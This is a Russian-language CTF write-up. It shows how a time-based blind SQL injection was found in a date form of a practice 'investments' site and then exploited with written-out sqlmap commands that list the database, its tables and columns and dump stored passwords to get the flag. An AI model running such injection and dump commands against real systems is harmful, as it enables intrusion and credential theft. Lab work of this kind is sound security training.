Главная страница сайта:
![index](https://leto25e.storage.yandex.net/rdisk/17b1ac1e46280b8842d536a71f3552fb1185d2d08978bc7e57e0f575e8ca8705/inf/D6exFlWeQPS9k_gHeVwmf3kwr7OjakugeWCp79pFmtf0pA-WKW0MPHitDZsdUuNTT44uu2jPrrKQC8BXlI83iQ==?uid=0&filename=2015-05-16%2002-23-19%2031337%20Investments%20-%20Google%20Chrome.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Видим, что дополнительных cookies (помимо сессии) не передается, GET параметров нет, файла robots.txt нет. Кнопки «Пополнить» и «Вывести» являются пустышками — на сервер данных не отправляется. Самая очевидная точка входа — поле ввода дат для истории счета.
При нажатии «показать» отправляется следующий POST запрос:
from=...&to=...&history=Показать
Подставим кавычку в поля to и from – получаем пустую страницу, свидетельствующую о том, что на сайте произошла ошибка.
Теперь от нас требуется раскрутить данную SQL-инъекцию.
Запустим sqlmap для автоматизации данного процесса.
Изучаем https://github.com/sqlmapproject/sqlmap/wiki/Usage — там все довольно наглядно.
python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=123" --forms
Похоже, что sqlmap вышел на след:
Жмем enter, и смотрим дальше:
Остальные параметры можно не тестировать, так как форма одна, поля to и from в ней равнозначны, поэтому тестирование второго параметра — трата времени.
Итак, мы нашли слепую Time-based инъекцию.
Sqlmap вообще говоря может найти следующие типы sql инъекций:
Boolean-based blind, Error-based, Union query-based, Stacked queries, Time-based blind.
Почему же он нашел слепую? Остальные выгоднее, так как проще в эксплуатации.
Дело в том, что есть еще поле «Доходность счета». В данном случае можно было обойтись одним SQL запросом, сразу посчитав доходность и вернув транзакции за период. Но, как это часто бывает, здесь выполняется два запроса. И если инъекция проходит в одном из них, второй запрос ломается, а нам отдается пустая страница (так как вывод ошибок отключен).
Что ж, тогда нам остается постепенно бинарным поиском вытягивать информацию из базы данных. Поручим это sqlmap.
python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL —current-db

Узнаем таблицы в текущей базе данных:
python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL --tables -D sqli

По всей видимости пользователи хранятся в hamsters.
Посмотрим, какие там есть колонки:
python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL --columns -T hamsters -D sqli

Найдем пароли:
python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL --dump -C pass -T hamsters -D sqli
Второй — флаг.